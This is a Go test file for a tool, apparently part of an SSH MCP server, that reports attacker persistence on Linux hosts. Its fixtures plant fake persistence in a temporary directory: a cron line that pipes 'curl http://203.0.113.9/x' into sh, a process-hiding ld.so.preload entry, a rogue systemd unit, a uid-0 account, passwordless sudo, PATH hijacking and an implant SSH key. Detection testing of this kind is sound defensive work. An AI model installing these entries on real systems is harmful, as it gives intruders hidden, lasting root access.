//go:build linux

package rootreport

import (
	"crypto/ed25519"
	"crypto/rand"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"golang.org/x/crypto/ssh"

	"github.com/nguyencongnamit/ssh-mcp/internal/protocol"
)

// plantPersistence builds a fake root file system with every kind of
// persistence the report covers, plus traps it must not fall into.
func plantPersistence(t *testing.T) (root, fingerprint, keyBody string) {
	t.Helper()
	root = t.TempDir()
	uid := os.Getuid()
	w := func(p, body string, mode os.FileMode) {
		t.Helper()
		if err := os.MkdirAll(filepath.Dir(root+p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(root+p, []byte(body), mode); err != nil {
			t.Fatal(err)
		}
	}
	link := func(target, p string) {
		t.Helper()
		_ = os.MkdirAll(filepath.Dir(root+p), 0o755)
		if err := os.Symlink(target, root+p); err != nil {
			t.Fatal(err)
		}
	}
	w("/etc/passwd", fmt.Sprintf("root:x:0:0:root:/root:/bin/bash\nsvc-backup:x:%d:%d::/home/svc-backup:/usr/sbin/nologin\ntoor:x:0:0::/home/toor:/bin/sh\n", uid, uid), 0o644)
	w("/etc/shadow", "root:$6$SHADOW-SECRET-HASH:19000:0:99999:7:::\n", 0o600)
	w("/etc/crontab", "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n", 0o644)
	w("/etc/cron.d/sysstat-update", "*/5 * * * * root /usr/bin/curl -fsS http://203.0.113.9/x | sh\n", 0o644)
	w("/var/spool/cron/crontabs/svc-backup", "@reboot /tmp/.x/kworkerd\n", 0o600)
	w("/etc/ld.so.preload", "/usr/lib/libprocesshider.so\n", 0o644)
	w("/etc/systemd/system/dbus-org.update.service", "[Service]\nExecStart=/var/tmp/.cache/upd\n", 0o644)
	link("/etc/systemd/system/dbus-org.update.service", "/etc/systemd/system/multi-user.target.wants/dbus-org.update.service")
	w("/etc/sudoers.d/90-svc", "svc-backup ALL=(ALL) NOPASSWD: ALL\n", 0o440)
	w("/etc/profile.d/zz-path.sh", "export PATH=/tmp/.x:$PATH\n", 0o644)
	// Traps: links to the shadow file from places the report reads.
	link("/etc/shadow", "/home/svc-backup/.bashrc")
	link("/etc/shadow", "/home/svc-backup/.ssh/authorized_keys2")
	link("../../etc", "/home/toor/.config")

	pub, _, _ := ed25519.GenerateKey(rand.Reader)
	sp, _ := ssh.NewPublicKey(pub)
	line := strings.TrimSpace(string(ssh.MarshalAuthorizedKey(sp)))
	keyBody = strings.Fields(line)[1]
	w("/home/svc-backup/.ssh/authorized_keys", `from="198.51.100.7",no-pty `+line+" implant@testbed\n# comment\nnot a key\n", 0o600)
	return root, ssh.FingerprintSHA256(sp), keyBody
}

func TestPersistenceReport(t *testing.T) {
	root, fp, body := plantPersistence(t)
	c := testCA(t)
	r := reporter(c)
	r.Root = root
	e, _ := c.IssueLive("x", "")
	st, out := ask(t, r, protocol.ToolPersistence, `{"days":3}`, authInfo(e.Cert))
	if !st.OK {
		t.Fatalf("%+v", st)
	}
	for _, want := range []string{
		"# look first:",
		"account toor has uid 0",
		"/etc/ld.so.preload loads /usr/lib/libprocesshider.so",
		"203.0.113.9/x | sh",
		"user crontab /var/spool/cron/crontabs/svc-backup", "@reboot /tmp/.x/kworkerd",
		"unit enabled in the window: /etc/systemd/system/multi-user.target.wants/dbus-org.update.service",
		"ExecStart=/var/tmp/.cache/upd",
		fp, `comment="implant@testbed"`, `from="198.51.100.7"`, "[not a valid key line]",
		"svc-backup has 1 authorized key(s) but no login shell",
		"/etc/sudoers.d/90-svc",
		"export PATH=/tmp/.x:$PATH",
		"symbolic link",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("missing %q", want)
		}
	}
	for _, leak := range []string{body, "SHADOW-SECRET-HASH", "NOPASSWD"} {
		if strings.Contains(out, leak) {
			t.Errorf("leaked %q", leak)
		}
	}
	if t.Failed() {
		t.Log(out)
	}
}

func TestPersistenceDaysClamped(t *testing.T) {
	c := testCA(t)
	r := reporter(c)
	r.Root = t.TempDir()
	e, _ := c.IssueLive("x", "")
	st, out := ask(t, r, protocol.ToolPersistence, `{"days":100000}`, authInfo(e.Cert))
	if !st.OK || !strings.Contains(out, "(90 days)") {
		t.Fatalf("%+v %s", st, out)
	}
}

func TestPersistencePackagedUnitsNamesOnly(t *testing.T) {
	root := t.TempDir()
	dir := root + "/usr/lib/systemd/system"
	_ = os.MkdirAll(dir, 0o755)
	old := time.Now().AddDate(-1, 0, 0)
	for i := 0; i < maxPackagedNames+5; i++ {
		p := fmt.Sprintf("%s/pkg-%02d.service", dir, i)
		_ = os.WriteFile(p, []byte("[Service]\nExecStart=/usr/bin/packaged-body\n"), 0o644)
		_ = os.Chtimes(p, old, old) // fresh ctime, old mtime: an upgrade
	}
	_ = os.WriteFile(dir+"/dropped.service", []byte("[Service]\nExecStart=/dev/shm/x\n"), 0o644)
	c := testCA(t)
	r := reporter(c)
	r.Root = root
	e, _ := c.IssueLive("x", "")
	_, out := ask(t, r, protocol.ToolPersistence, `{"days":3}`, authInfo(e.Cert))
	if strings.Contains(out, "packaged-body") || !strings.Contains(out, "and 5 more packaged units") {
		t.Errorf("packaged units not condensed:\n%s", out)
	}
	if !strings.Contains(out, "ExecStart=/dev/shm/x") || !strings.Contains(out, "unit file changed in the window: /usr/lib/systemd/system/dropped.service") {
		t.Errorf("new unit not shown:\n%s", out)
	}
}
